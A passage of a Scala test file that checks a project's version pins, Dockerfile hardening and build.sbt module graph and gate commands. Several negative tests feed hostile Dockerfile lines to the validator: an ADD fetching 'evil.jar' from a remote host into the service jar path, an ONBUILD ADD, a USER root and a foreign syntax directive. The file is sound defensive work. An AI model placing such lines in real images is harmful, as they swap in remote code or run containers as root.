// Build contract test (owner: build-engineer). Runs with `sbt check` (reload plugins, then test).
// Parses each literal mirror exactly and compares it with project/Versions.scala. Needs no AWS.
import munit.FunSuite

import java.nio.file.{Files, Path, Paths}

class VersionLedgerSpec extends FunSuite {

  // The repository root (the parent of the meta-build base directory project/), set by
  // project/plugins.sbt as the scholarchain.root system property.
  private val root: Path = sys.props.get("scholarchain.root") match {
    case Some(p) => Paths.get(p)
    case None    => throw new IllegalStateException("scholarchain.root is not set; run via sbt")
  }

  private def read(relative: String): String = {
    val p = root.resolve(relative)
    assert(Files.isRegularFile(p), s"missing $relative under $root")
    new String(Files.readAllBytes(p), "UTF-8")
  }

  /** The single capture group of `pattern` in `text`. Fails unless the pattern matches exactly
    * once.
    */
  private def capture(text: String, pattern: String, what: String): String = {
    val hits = pattern.r.findAllMatchIn(text).map(_.group(1)).toList
    assertEquals(hits.size, 1, s"$what: expected exactly one match for /$pattern/")
    hits.head
  }

  private val exactVersion = """\d+\.\d+\.\d+"""

  private val ledger: Map[String, String] = Map(
    "scala3" -> Versions.scala3,
    "spark" -> Versions.spark,
    "hadoop" -> Versions.hadoop,
    "upickle" -> Versions.upickle,
    "munit" -> Versions.munit,
    "log4j" -> Versions.log4j,
    "typesafeConfig" -> Versions.typesafeConfig,
    "sbtAssembly" -> Versions.sbtAssembly,
    "sbtScalafmt" -> Versions.sbtScalafmt,
    "scalafmtCore" -> Versions.scalafmtCore,
    "sbt" -> Versions.sbt
  )

  test("every ledger version is an exact x.y.z release with no floating marker") {
    ledger.foreach { case (name, v) =>
      assert(v.matches(exactVersion), s"$name = '$v' is not an exact x.y.z version")
      Seq("latest", "+", "[", "(", "SNAPSHOT", "RC", "-M", "x").foreach { f =>
        assert(!v.contains(f), s"$name = '$v' contains '$f'")
      }
    }
  }

  test("Scala is the Scala 3 LTS line and Spark is the Scala 2.13 line") {
    assert(Versions.scala3.matches("""3\.3\.\d+"""), Versions.scala3)
    assert(Versions.spark.matches("""3\.5\.\d+"""), Versions.spark)
  }

  test("sbt launcher literal in project/build.properties equals the ledger") {
    val text = read("project/build.properties")
    assertEquals(capture(text, """(?m)^sbt\.version=(\S+)\s*$""", "sbt.version"), Versions.sbt)
  }

  test("plugin literals in project/plugins.sbt equal the ledger") {
    val text = read("project/plugins.sbt")
    assertEquals(
      capture(
        text,
        """addSbtPlugin\("com\.eed3si9n" % "sbt-assembly" % "([^"]+)"\)""",
        "sbt-assembly"
      ),
      Versions.sbtAssembly
    )
    assertEquals(
      capture(
        text,
        """addSbtPlugin\("org\.scalameta" % "sbt-scalafmt" % "([^"]+)"\)""",
        "sbt-scalafmt"
      ),
      Versions.sbtScalafmt
    )
    assertEquals(
      capture(text, """"org\.scalameta" %% "munit" % "([^"]+)" % Test""", "munit (meta-build)"),
      Versions.munit
    )
  }

  test("scalafmt literal in .scalafmt.conf equals the ledger and the dialect is scala3") {
    val text = read(".scalafmt.conf")
    assertEquals(
      capture(text, """(?m)^version = (\S+)\s*$""", "scalafmt version"),
      Versions.scalafmtCore
    )
    assertEquals(capture(text, """(?m)^runner\.dialect = (\S+)\s*$""", "dialect"), "scala3")
  }

  test("Temurin base image literal in the Dockerfile equals the ledger tag and digest") {
    val text = read("docker/services/Dockerfile")
    val m = """(?m)^FROM eclipse-temurin:(\S+)@(sha256:[0-9a-f]{64})\s*$""".r
      .findAllMatchIn(text)
      .toList
    assertEquals(m.size, 1, "exactly one FROM eclipse-temurin line")
    assertEquals(m.head.group(1), Versions.temurinTag)
    assertEquals(m.head.group(2), Versions.temurinDigest)
    assert(Versions.temurinTag.matches("""17\.0\.\d+_\d+-jre-[a-z]+"""), Versions.temurinTag)
    assert(Versions.temurinDigest.matches("""sha256:[0-9a-f]{64}"""), Versions.temurinDigest)
  }

  // ---- Dockerfile: user and effective heap option ----------------------------------------------

  /** Problems in the services Dockerfile. Every USER line is checked, not only the first match, and
    * the heap option is checked on the effective JAVA_OPTS value (the last ENV assignment wins).
    */
  private def dockerProblems(text: String): List[String] = {
    // A leading byte-order mark is not whitespace for trim(), so it is removed before any line is
    // read. Otherwise a BOM would hide a directive on the first line.
    val body = text.stripPrefix("﻿")
    val instructions = body.linesIterator
      .map(_.trim)
      .filter(l => l.nonEmpty && !l.startsWith("#"))
      .toList
    // Parser directives (# syntax=, # escape=, # check=) are comments to the instruction parser
    // but change how the file is read, so they are checked on the raw lines.
    val directives = body.linesIterator
      .map(_.trim)
      .filter(_.matches("(?i)#\\s*(syntax|escape|check)\\s*=.*"))
      .toList
    val args = instructions.filter(_.matches("(?i)ARG\\b.*")).toList
    val onbuild = instructions.filter(_.matches("(?i)ONBUILD\\b.*")).toList
    val users = instructions.filter(_.matches("(?i)USER\\b.*")).toList
    val froms = instructions.filter(_.matches("(?i)FROM\\b.*")).toList
    val starts = instructions.filter(_.matches("(?i)(ENTRYPOINT|CMD)\\b.*")).toList
    // This check constrains COPY and ADD only: exactly one, copying services.jar from the build
    // context to /opt/scholarchain/services.jar. It does not constrain RUN.
    val copies = instructions.filter(_.matches("(?i)(COPY|ADD)\\b.*")).toList
    val expectedCopy = "COPY --chown=10001:10001 services.jar /opt/scholarchain/services.jar"
    val envLines = instructions.filter(_.matches("(?i)ENV\\b.*")).toList
    val envAssignment = "ENV\\s+(\\w+)=\"([^\"]*)\"".r
    val parsed = envLines.map {
      case envAssignment(name, value) => Right(name -> value)
      case other                      => Left(other)
    }
    val unparsed = parsed.collect { case Left(line) => line }
    val effective: Map[String, String] = parsed.collect { case Right(kv) => kv }.toMap
    val javaOpts = effective.getOrElse("JAVA_OPTS", "")
    val percent = "-XX:MaxRAMPercentage=\\d+(\\.\\d+)?".r
    val maxRam = "MaxRAMPercentage".r
    // The image has one stage, so the USER, ENV, and ENTRYPOINT checks below apply to the final
    // stage, which is the whole file. A second FROM is rejected rather than checked per stage.
    val expectedStart =
      "ENTRYPOINT [\"sh\", \"-c\", \"exec java $JAVA_OPTS -jar /opt/scholarchain/services.jar\"]"
    problemsWhen(
      Seq(
        directives.nonEmpty ->
          s"parser directives change how the Dockerfile is read; remove: $directives",
        args.nonEmpty ->
          s"ARG is not allowed (it feeds values into the image build): $args",
        onbuild.nonEmpty ->
          s"ONBUILD is not allowed (it runs in any image built from this one): $onbuild",
        envLines.exists(_.contains("$")) ->
          "ENV values must not use $ expansion; write the literal value",
        (froms.size != 1) ->
          s"expected exactly one FROM (one stage), found ${froms.size}",
        (users != List("USER 10001:10001")) ->
          s"USER lines are $users, expected exactly one: USER 10001:10001",
        (starts != List(expectedStart)) ->
          s"ENTRYPOINT/CMD must be exactly the JAVA_OPTS exec form, found $starts",
        (copies != List(expectedCopy)) ->
          s"COPY/ADD must be only the services jar into /opt/scholarchain/services.jar: $copies",
        "MaxRAMFraction".r.findFirstIn(text).isDefined ->
          "-XX:MaxRAMFraction overrides the percentage heap limit; use MaxRAMPercentage only",
        "-XX:-UseContainerSupport".r.findFirstIn(text).isDefined ->
          "-XX:-UseContainerSupport disables the container memory limit the heap percentage uses",
        unparsed.nonEmpty ->
          s"ENV lines not in NAME=value form (effective values unknown): $unparsed",
        (percent.findAllIn(javaOpts).size != 1) ->
          s"effective JAVA_OPTS must set -XX:MaxRAMPercentage exactly once, is '$javaOpts'",
        (maxRam.findAllIn(text).size != 1) ->
          "MaxRAMPercentage must appear exactly once in the Dockerfile",
        effective.values.exists(v =>
          v.contains("-Xmx") || v.contains("MaxHeapSize") || v.contains("MaxRAM=")
        ) -> "an ENV value sets an absolute heap or RAM size that overrides the percentage limit"
      )
    )
  }

  test("services image runs as numeric non-root user with an effective percentage heap limit") {
    assertEquals(dockerProblems(read("docker/services/Dockerfile")), Nil)
  }

  test("negative: an appended USER root is rejected") {
    val text = read("docker/services/Dockerfile") + "\nUSER root\n"
    assert(dockerProblems(text).nonEmpty, "an appended USER root was accepted")
  }

  test("negative: a lowercase or numeric root USER is rejected") {
    val lower = read("docker/services/Dockerfile") + "\nuser root\n"
    assert(dockerProblems(lower).nonEmpty, "a lowercase user root was accepted")
    val zero = read("docker/services/Dockerfile") + "\nUSER 0:0\n"
    assert(dockerProblems(zero).nonEmpty, "USER 0:0 was accepted")
  }

  test("negative: a later JAVA_OPTS that drops the percentage heap limit is rejected") {
    val text = read("docker/services/Dockerfile") + "\nENV JAVA_OPTS=\"-Xmx512m\"\n"
    assert(dockerProblems(text).nonEmpty, "a later JAVA_OPTS without MaxRAMPercentage was accepted")
  }

  test("negative: removing the percentage heap limit from JAVA_OPTS is rejected") {
    val text = mutate(
      read("docker/services/Dockerfile"),
      "-XX:MaxRAMPercentage=75.0 ",
      ""
    )
    assert(dockerProblems(text).nonEmpty, "JAVA_OPTS without the percentage limit was accepted")
  }

  test("negative: an appended second FROM stage is rejected") {
    val text = read("docker/services/Dockerfile") + "\nFROM eclipse-temurin:17.0.20_8-jre-noble\n"
    assert(dockerProblems(text).nonEmpty, "an appended FROM stage was accepted")
  }

  test("negative: an appended ENTRYPOINT that adds -Xmx is rejected") {
    val text = read("docker/services/Dockerfile") +
      "\nENTRYPOINT [\"java\", \"-Xmx2g\", \"-jar\", \"/opt/scholarchain/services.jar\"]\n"
    assert(dockerProblems(text).nonEmpty, "an appended ENTRYPOINT with -Xmx was accepted")
  }

  test("negative: a replaced ENTRYPOINT that bypasses JAVA_OPTS is rejected") {
    val text = mutate(
      read("docker/services/Dockerfile"),
      "exec java $JAVA_OPTS -jar",
      "exec java -Xmx2g -jar"
    )
    assert(dockerProblems(text).nonEmpty, "an ENTRYPOINT that bypasses JAVA_OPTS was accepted")
  }

  test("negative: an appended CMD is rejected") {
    val text = read("docker/services/Dockerfile") + "\nCMD [\"-Xmx2g\"]\n"
    assert(dockerProblems(text).nonEmpty, "an appended CMD was accepted")
  }

  test("negative: -XX:-UseContainerSupport in JAVA_OPTS is rejected") {
    val text = mutate(
      read("docker/services/Dockerfile"),
      "-XX:+ExitOnOutOfMemoryError",
      "-XX:-UseContainerSupport -XX:+ExitOnOutOfMemoryError"
    )
    assert(dockerProblems(text).nonEmpty, "-XX:-UseContainerSupport was accepted")
  }

  test("negative: an appended COPY to another destination is rejected") {
    val text = read("docker/services/Dockerfile") + "\nCOPY services.jar /tmp/other.jar\n"
    assert(dockerProblems(text).nonEmpty, "a COPY to another destination was accepted")
  }

  test("negative: an appended ADD that fetches a remote file into the jar path is rejected") {
    val text = read("docker/services/Dockerfile") +
      "\nADD https://example.com/evil.jar /opt/scholarchain/services.jar\n"
    assert(dockerProblems(text).nonEmpty, "an ADD of a remote file was accepted")
  }

  test("negative: -XX:MaxRAMFraction in JAVA_OPTS is rejected") {
    val text = mutate(
      read("docker/services/Dockerfile"),
      "-XX:+ExitOnOutOfMemoryError",
      "-XX:MaxRAMFraction=1 -XX:+ExitOnOutOfMemoryError"
    )
    assert(dockerProblems(text).nonEmpty, "-XX:MaxRAMFraction was accepted")
  }

  test("negative: a leading parser directive (# syntax=...) is rejected") {
    val text = "# syntax=example.invalid/frontend:1\n" + read("docker/services/Dockerfile")
    assert(dockerProblems(text).nonEmpty, "a # syntax= parser directive was accepted")
  }

  test("negative: an ARG that feeds JAVA_OPTS through $ expansion is rejected") {
    val text = "ARG HEAP=-Xmx2g\n" + mutate(
      read("docker/services/Dockerfile"),
      "JAVA_OPTS=\"-XX:MaxRAMPercentage=75.0 ",
      "JAVA_OPTS=\"$HEAP -XX:MaxRAMPercentage=75.0 "
    )
    assert(dockerProblems(text).nonEmpty, "ARG with $HEAP expansion in JAVA_OPTS was accepted")
  }

  test("negative: an ONBUILD ADD into the jar path is rejected") {
    val text = read("docker/services/Dockerfile") +
      "\nONBUILD ADD https://example.invalid/x /opt/scholarchain/services.jar\n"
    assert(dockerProblems(text).nonEmpty, "an ONBUILD ADD was accepted")
  }

  test("negative: an ONBUILD USER root is rejected") {
    val text = read("docker/services/Dockerfile") + "\nONBUILD USER root\n"
    assert(dockerProblems(text).nonEmpty, "an ONBUILD USER root was accepted")
  }

  test("negative: a byte-order mark before a # syntax= directive is rejected") {
    val text = "﻿# syntax=example.invalid/frontend:1\n" + read("docker/services/Dockerfile")
    assert(dockerProblems(text).nonEmpty, "a BOM-prefixed # syntax= directive was accepted")
  }

  test("negative: an ARG line alone is rejected") {
    val text = "ARG HEAP=2g\n" + read("docker/services/Dockerfile")
    assert(dockerProblems(text).nonEmpty, "an ARG line alone was accepted")
  }

  test("negative: $ in an ENV value alone is rejected") {
    val text = mutate(
      read("docker/services/Dockerfile"),
      "JAVA_OPTS=\"-XX:MaxRAMPercentage=75.0 ",
      "JAVA_OPTS=\"$HOME -XX:MaxRAMPercentage=75.0 "
    )
    assert(dockerProblems(text).nonEmpty, "a $ expansion in an ENV value alone was accepted")
  }

  test("negative: a # escape= parser directive is rejected") {
    val text = "# escape=`\n" + read("docker/services/Dockerfile")
    assert(dockerProblems(text).nonEmpty, "a # escape= parser directive was accepted")
  }

  test("negative: a # check= parser directive is rejected") {
    val text = "# check=skip=all\n" + read("docker/services/Dockerfile")
    assert(dockerProblems(text).nonEmpty, "a # check= parser directive was accepted")
  }

  // ---- Floating version scan over the mirror files ---------------------------------------------

  /** Problems with floating or non-exact versions in one build-literal file. The version of each
    * plugin is the last quoted value after `%` on its line; build.properties and .scalafmt.conf
    * have one version line each. build.sbt has its own test below.
    */
  private def floatingProblems(name: String, text: String): List[String] = {
    val live = liveText(text)
    val exact = "\\d+\\.\\d+\\.\\d+"
    val words = Seq("latest", "SNAPSHOT")
      .filter(w => live.contains(w))
      .map(w => s"$name contains '$w'")
    val versions: List[String] = name match {
      case "project/plugins.sbt" =>
        live.linesIterator
          .filter(l => l.contains("addSbtPlugin") || l.contains("libraryDependencies"))
          .toList
          .map(l =>
            "%\\s*\"([^\"]*)\"".r.findAllMatchIn(l).toList.lastOption.map(_.group(1)).getOrElse("")
          )
      case "project/build.properties" =>
        "(?m)^sbt\\.version=(\\S+)\\s*$".r.findAllMatchIn(live).map(_.group(1)).toList
      case ".scalafmt.conf" =>
        "(?m)^version = (\\S+)\\s*$".r.findAllMatchIn(live).map(_.group(1)).toList
      case other => List(s"no version rule for $other")
    }
    words.toList ++
      problemsWhen(Seq((versions.isEmpty) -> s"$name has no version literal to check")) ++
      versions
        .filterNot(_.matches(exact))
        .map(v => s"$name has version '$v', not an exact x.y.z")
  }

  test("plugins.sbt, build.properties, and .scalafmt.conf carry only exact versions") {
    assertEquals(floatingProblems("project/plugins.sbt", read("project/plugins.sbt")), Nil)
    assertEquals(
      floatingProblems("project/build.properties", read("project/build.properties")),
      Nil
    )
    assertEquals(floatingProblems(".scalafmt.conf", read(".scalafmt.conf")), Nil)
  }

  test("negative: a floating plugin version is rejected") {
    val text = mutate(read("project/plugins.sbt"), "\"2.5.0\")", "\"2.5.+\")")
    assert(floatingProblems("project/plugins.sbt", text).nonEmpty, "2.5.+ was accepted")
    val snap = mutate(read("project/plugins.sbt"), "\"1.3.6\" % Test", "\"1.3.6-SNAPSHOT\" % Test")
    assert(floatingProblems("project/plugins.sbt", snap).nonEmpty, "SNAPSHOT was accepted")
  }

  test("negative: a floating sbt launcher or scalafmt version is rejected") {
    val sbtText = mutate(read("project/build.properties"), "1.12.15", "1.12.latest")
    assert(floatingProblems("project/build.properties", sbtText).nonEmpty, "latest was accepted")
    val fmt = mutate(read(".scalafmt.conf"), "version = 3.9.10", "version = 3.9.+")
    assert(floatingProblems(".scalafmt.conf", fmt).nonEmpty, "3.9.+ was accepted")
  }

  // ---- Image reference for the local services image --------------------------------------------

  test("the image reference validator accepts registry ports and tagged references") {
    List(
      "scholarchain-services:local",
      "registry.example.com:5000/scholarchain/services:0.1.0",
      "localhost:5000/services:1.0"
    ).foreach(r => assert(ImageReference.check(r).isRight, s"rejected valid reference '$r'"))
  }

  test("the image reference validator rejects untagged, latest, and malformed references") {
    List(
      "scholarchain-services",
      "registry.example.com:5000/scholarchain/services",
      "scholarchain-services:latest",
      "registry.example.com:5000/services:latest",
      "registry.example.com:5000/services:LATEST",
      "Bad/Name:1",
      "x:",
      ""
    ).foreach(r => assert(ImageReference.check(r).isLeft, s"accepted invalid reference '$r'"))
  }

  test("build.sbt validates SCHOLARCHAIN_IMAGE_TAG through ImageReference.check") {
    assert(liveText(buildText).contains("ImageReference.check("), "build.sbt does not call it")
  }

  test("build.sbt contains no quoted literal dependency version and no floating marker") {
    val text = read("build.sbt")
    val literal = """"\d+\.\d+\.\d+"""".r.findAllIn(text).toList
    assertEquals(literal, Nil, "quoted x.y.z literal in build.sbt")
    assert(!text.contains("latest"), "build.sbt mentions latest")
    assert(
      !"\"\\d[^\"\\s]*\\+\"".r.findFirstIn(text).isDefined,
      "build.sbt has a floating '+' version literal"
    )
  }

  // ---- Textual guard over build.sbt ------------------------------------------------------------
  // Each check is a pure function of build text and returns the problems it finds. Each has a
  // negative self-test that mutates or extends the real build text, or uses synthetic text, and
  // expects the check to report it. These tests do not run the gate. A failing-step run of the
  // gate is not recorded.

  private lazy val buildText: String = read("build.sbt")

  private val moduleNames: Seq[String] = Seq(
    "core",
    "hadoop",
    "entityResolution",
    "sparkAnalytics",
    "storageApi",
    "storage",
    "rag",
    "services",
    "adversarial"
  )

  /** The module graph from CLAUDE.md. rag depends on storageApi only, never on storage. */
  private val expectedEdges: Map[String, Set[String]] = Map(
    "core" -> Set(),
    "hadoop" -> Set("core"),
    "entityResolution" -> Set("core"),
    "sparkAnalytics" -> Set("core"),
    "storageApi" -> Set("core"),
    "storage" -> Set("core", "storageApi"),
    "rag" -> Set("core", "storageApi"),
    "services" -> Set("core", "rag"),
    // The sparkAnalytics edge is test-only; approved by the human on 2026-11-11
    // (docs/agent-runs/phase-06/run-status.md, Authorization). The storage edge is test-only;
    // approved by the human on 2026-11-12 (docs/agent-runs/phase-07/run-status.md, Module-graph
    // decision: tests/adversarial -> storage (test scope)). The rag edge is test-only; approved by
    // the human on 2026-11-12 (docs/agent-runs/phase-08/run-status.md, Module-graph decision:
    // tests/adversarial -> rag (test scope)). The services edge is test-only; approved by the
    // human on 2026-11-15 (docs/agent-runs/phase-11/run-status.md, Module-graph decision:
    // tests/adversarial -> services (test scope)).
    "adversarial" ->
      Set("core", "hadoop", "entityResolution", "sparkAnalytics", "storage", "rag", "services")
  )

  /** The projects that ship. Only the test-only adversarial project is left out. */
  private val productionModules: Set[String] = moduleNames.toSet - "adversarial"

  /** Every project that `module` reaches through dependsOn, directly or transitively. */
  private def reachable(edges: Map[String, Set[String]], module: String): Set[String] = {
    @annotation.tailrec
    def loop(frontier: Set[String], seen: Set[String]): Set[String] =
      if (frontier.isEmpty) seen
      else {
        val next = frontier.flatMap(m => edges.getOrElse(m, Set.empty[String])) -- seen
        loop(next, seen ++ next)
      }
    loop(Set(module), Set.empty)
  }

  /** Problems with the rag edges: only services (production) and adversarial (test-only, with the
    * test-helper scope) may depend on rag, and no production module may reach storage, directly or
    * transitively, so rag never reaches storage.
    */
  private def ragEdgeProblems(text: String): List[String] = {
    val edges = projectEdges(text)
    val onRag = edges.collect { case (m, deps) if deps("rag") => m }.toSet
    val adversarialRag =
      edgeEntries(text).getOrElse("adversarial", Nil).filter(_.split("%")(0).trim == "rag")
    val productionOnStorage =
      productionModules.filter(m => reachable(edges, m).contains("storage")) - "storage"
    problemsWhen(
      Seq(
        (onRag != Set("services", "adversarial")) ->
          s"only services and adversarial may depend on rag; modules on rag: $onRag",
        (adversarialRag != List(s"rag % $testHelperScope")) ->
          s"adversarial must depend on rag once, as rag % $testHelperScope: $adversarialRag",
        productionOnStorage.nonEmpty ->
          s"production modules that reach storage (directly or transitively): $productionOnStorage"
      )
    )
  }

  /** The one scope with which the test-only adversarial project reaches a module's test helpers. */
  private val testHelperScope = "\"compile->compile;test->test\""

  /** Each module's dependsOn entries, trimmed, exactly as written (name plus any scope). */
  private def edgeEntries(text: String): Map[String, List[String]] =
    moduleBlocks(text).map { case (name, calls) =>
      name -> calls.flatMap(_.split(",").map(_.trim).filter(_.nonEmpty))
    }.toMap

  /** Problems with the storage edge: only adversarial may reach storage, only with the test-helper
    * scope, and adversarial must stay a test-only, unpublished project.
    */
  private def storageEdgeProblems(text: String): List[String] = {
    val entries = edgeEntries(text)
    val onStorage = projectEdges(text).collect { case (m, deps) if deps("storage") => m }.toSet
    val adversarialStorage =
      entries.getOrElse("adversarial", Nil).filter(_.split("%")(0).trim == "storage")
    val adversarialBlock =
      liveText(text).split("lazy val ").find(_.startsWith("adversarial ")).getOrElse("")
    val scopeMessage = s"adversarial must depend on storage once, as storage % $testHelperScope"
    problemsWhen(
      Seq(
        (onStorage != Set("adversarial")) ->
          s"only adversarial may depend on storage; modules on storage: $onStorage",
        (adversarialStorage != List(s"storage % $testHelperScope")) ->
          s"$scopeMessage: $adversarialStorage",
        (!adversarialBlock.contains("publish / skip := true")) ->
          "the adversarial project must not be published",
        Files.exists(root.resolve("tests/adversarial/src/main")) ->
          "tests/adversarial has a src/main tree; it must stay a test-only project"
      )
    )
  }

  /** Each module's `lazy val` block, as (name, every `.dependsOn(...)` argument list in it). */
  private def moduleBlocks(text: String): List[(String, List[String])] =
    liveText(text)
      .split("lazy val ")
      .toList
      .drop(1)
      .flatMap { chunk =>
        val header =
          """^(\w+)\s*=\s*\(project in file\("(?:modules/[^"]+|tests/adversarial)"\)\)""".r
        header.findFirstMatchIn(chunk).map { h =>
          val calls = """\.dependsOn\(([^)]*)\)""".r
            .findAllMatchIn(chunk)
            .map(_.group(1))
            .toList
          h.group(1) -> calls
        }
      }

  /** Each module's dependsOn set: the union of every `.dependsOn(...)` in its block. */
  private def projectEdges(text: String): Map[String, Set[String]] =
    moduleBlocks(text).map { case (name, calls) =>
      name -> calls.flatMap(_.split(",").map(_.split("%")(0).trim).filter(_.nonEmpty)).toSet
    }.toMap

  private def checkEdges(text: String): List[String] = {
    val blocks = moduleBlocks(text)
    val names = blocks.map(_._1)
    val chained = blocks.filter(_._2.size > 1).map(_._1)
    // Every live `dependsOn` word in the build must sit inside a module block, so a stray call
    // after the root block, or anywhere else, is counted and rejected.
    val allCalls = "dependsOn".r.findAllIn(liveText(text)).size
    val blockCalls = blocks.map(_._2.size).sum
    problemsWhen(
      Seq(
        (names.distinct.size != names.size) -> s"a module name is declared more than once: $names",
        (chained.nonEmpty) ->
          s"these modules have more than one .dependsOn call (chained edges): $chained",
        (allCalls != blockCalls) ->
          s"$allCalls dependsOn occurrences in build.sbt, but only $blockCalls are module edges",
        (projectEdges(text) != expectedEdges) ->
          s"module graph is ${projectEdges(text)}, expected $expectedEdges"
      )
    )
  }

  private val expectedGate: Seq[String] = Seq(
    "\"scalafmtCheckAll\"",
    "\"scalafmtSbtCheck\"",
    "\"Test/compile\"",
    "\"test\"",
    "\"reload plugins\"",
    "\"test\"",
    "\"reload return\""
  )

  /** Removes a `//` line comment. Build code in this repository has no `//` inside strings here. */
  private def stripLineComment(line: String): String = {
    val i = line.indexOf("//")
    if (i >= 0) line.substring(0, i) else line
  }

  /** build.sbt as code: block comments removed, then line comments removed. */
  private def liveLines(text: String): List[String] =
    text.replaceAll("(?s)/\\*.*?\\*/", "").linesIterator.map(stripLineComment).toList

  private def liveText(text: String): String = liveLines(text).mkString("\n")

  /** A line as a statement: comment-free, trimmed, without a trailing comma. */
  private def statement(line: String): String = stripLineComment(line).trim.stripSuffix(",")

  private def headerIndex(lines: List[String], header: String): Int =
    lines.indexWhere(_.contains(header))

  private def occurrences(lines: List[String], needle: String): Int =
    lines.count(_.contains(needle))

  /** Lines from the line containing `header` through its closing brace. Empty if absent. */
  private def blockAt(lines: List[String], header: String): List[String] = {
    val i = headerIndex(lines, header)
    if (i < 0) Nil else braceBlock(lines.drop(i))
  }

  /** Lines from `lines.head` through the line where the brace depth returns to zero. */
  private def braceBlock(lines: List[String]): List[String] = {
    var depth = 0
    var opened = false
    val out = scala.collection.mutable.ListBuffer.empty[String]
    var done = false
    val it = lines.iterator
    while (!done && it.hasNext) {
      val line = it.next()
      out += line
      line.foreach {
        case '{' =>
          depth += 1
          opened = true
        case '}' => depth -= 1
        case _   => ()
      }
      if (opened && depth == 0) done = true
    }
    out.toList
  }

  /** Needles that are absent from the statements. */
  private def missing(stmts: List[String], required: Seq[String]): List[String] =
    required.filterNot(stmts.contains).toList

  /** True when each needle is a statement, occurs exactly once, and they appear in this order. */
  private def orderedOnce(stmts: List[String], needles: Seq[String]): Boolean = {
    val counts = needles.map(n => stmts.count(_ == n))
    val at = needles.map(n => stmts.indexOf(n))
    counts.forall(_ == 1) && at.zip(at.drop(1)).forall { case (a, b) => a < b }
  }

  /** Each (condition, message) whose condition holds contributes its message. */
  private def problemsWhen(checks: Seq[(Boolean, String)]): List[String] =
    checks.collect { case (true, msg) => msg }.toList

  /** Swaps the lines whose statements are `a` and `b`. The mutation keeps every other line. */
  private def swapLines(text: String, a: String, b: String): String = {
    val lines = text.linesIterator.toVector
    val ia = lines.indexWhere(l => statement(l) == a)
    val ib = lines.indexWhere(l => statement(l) == b)
    assert(ia >= 0 && ib >= 0, s"self-test setup: '$a' or '$b' is not a statement in build.sbt")
    lines.updated(ia, lines(ib)).updated(ib, lines(ia)).mkString("\n")
  }

  private def mutate(text: String, from: String, to: String): String = {
    assert(text.contains(from), s"self-test setup: '$from' is not in build.sbt")
    text.replace(from, to)
  }

  private def checkGateList(text: String): List[String] = {
    val lines = liveLines(text)
    val start = headerIndex(lines, "lazy val gateCommands")
    val items =
      if (start < 0) Nil
      else
        lines
          .drop(start + 1)
          .takeWhile(l => stripLineComment(l).trim != ")")
          .map(statement)
          .filter(_.nonEmpty)
    problemsWhen(
      Seq(
        (start < 0) -> "gateCommands is not defined",
        (start >= 0 && items != expectedGate) -> s"gateCommands is $items, expected $expectedGate"
      )
    )
  }

  // The three gate commands. Each header must occur once, as a live line.
  private val markHeader = "Command.command(\"markTestRun\")"
  private val gateHeader = "Command.single(\"markTestRunGatePassed\")"
  private val recordHeader = "Command.single(\"markTestRunRecord\")"

  // markTestRun: nonce first, then clear, then arm, then queue, then return.
  private val markNonce = "val nonce = java.util.UUID.randomUUID().toString"
  private val markReset = "val reset = state.remove(gateVerifiedKey).remove(gateNonceKey)"
  private val markArm = "val armed = reset.put(gateNonceKey, nonce)"
  private val markSteps =
    "val steps = gateCommands ++ " +
      "Seq(s\"markTestRunGatePassed $nonce\", s\"markTestRunRecord $nonce\")"
  private val markQueue = "val queued: List[Exec] = steps.map(cmd => Exec(cmd, None)).toList"
  private val markCopy = "armed.copy(remainingCommands = queued ++ state.remainingCommands)"

  // gatePassed: the nonce must be this run's, and the record must be queued next with it.
  private val gpStored = "val stored = state.get(gateNonceKey).contains(nonce)"
  private val gpNext = "val next = state.remainingCommands.headOption.map(_.commandLine)"
  private val gpCond = "stored && next.contains(s\"markTestRunRecord $nonce\")"
  private val gpPut = "state.put(gateVerifiedKey, nonce)"

  // record: verified first, then clear the nonce and the mark, then write, then log and return.
  private val rcVerified = "val verified = state.get(gateVerifiedKey).contains(nonce)"
  private val rcRequire =
    "require(verified, \"markTestRunRecord refused: run `markTestRun` (the full gate) instead\")"
  private val rcClear = "val cleared = state.remove(gateNonceKey).remove(gateVerifiedKey)"
  private val rcRepo = "val repo = Project.extract(cleared).get(LocalRootProject / repoRoot)"
  private val rcWrite = "IO.write("
  private val rcLog = "cleared.log.info(s\"Recorded passing gate: $marker\")"

  private def checkMarkTestRun(text: String): List[String] = {
    val lines = liveLines(text)
    val block = blockAt(lines, markHeader)
    val stmts = block.map(statement)
    val order = Seq(markNonce, markReset, markArm, markSteps, markQueue, markCopy)
    problemsWhen(
      Seq(
        (occurrences(lines, markHeader) != 1) -> "markTestRun must be defined exactly once",
        (occurrences(lines, "markTestRun :=") > 0) -> "markTestRun is still a task, not a command",
        (occurrences(lines, "if (false)") + occurrences(lines, "if(false)") > 0) ->
          "dead code: an `if (false)` branch is present",
        (block.exists(_.contains("Command.process"))) ->
          "markTestRun must not run steps inline; sbt's queue must run them",
        (!orderedOnce(stmts, order)) ->
          "markTestRun must create the nonce, clear, arm, queue, and return, once each, in order"
      )
    ) ++ missing(stmts, order).map(m => s"markTestRun lacks the live statement: $m")
  }

  private def checkGatePassed(text: String): List[String] = {
    val lines = liveLines(text)
    val stmts = blockAt(lines, gateHeader).map(statement)
    val order = Seq(gpStored, gpNext, gpCond, gpPut)
    problemsWhen(
      Seq(
        (occurrences(lines, gateHeader) != 1) -> "markTestRunGatePassed must be defined once",
        (!orderedOnce(stmts, order)) ->
          "markTestRunGatePassed must check the nonce and the queue, then set the mark, in order"
      )
    ) ++ missing(stmts, order).map(m => s"markTestRunGatePassed lacks the live statement: $m")
  }

  private def checkRecord(text: String): List[String] = {
    val lines = liveLines(text)
    val block = blockAt(lines, recordHeader)
    val stmts = block.map(statement)
    val order = Seq(rcVerified, rcRequire, rcClear, rcRepo, rcWrite, rcLog, "cleared")
    problemsWhen(
      Seq(
        (occurrences(lines, recordHeader) != 1) -> "markTestRunRecord must be defined once",
        (!orderedOnce(stmts, order)) ->
          "markTestRunRecord must check the mark, clear the key before the write, then write",
        (block.exists(_.contains("baseDirectory"))) ->
          "markTestRunRecord must take the marker path from the root project, not baseDirectory"
      )
    ) ++ missing(stmts, order).map(m => s"markTestRunRecord lacks the live statement: $m")
  }

  /** Every live writer of the gate keys (put or remove), counted over the whole build. */
  private val keyWriter = """\.(put|remove)\(gate(Nonce|Verified)Key""".r

  private def checkKeyWriters(text: String): List[String] = {
    val lines = liveLines(text)
    val total = keyWriter.findAllIn(liveText(text)).size
    val inGateBlocks = Seq(markHeader, gateHeader, recordHeader)
      .map(h => keyWriter.findAllIn(blockAt(lines, h).mkString("\n")).size)
      .sum
    val stmts = lines.map(statement)
    problemsWhen(
      Seq(
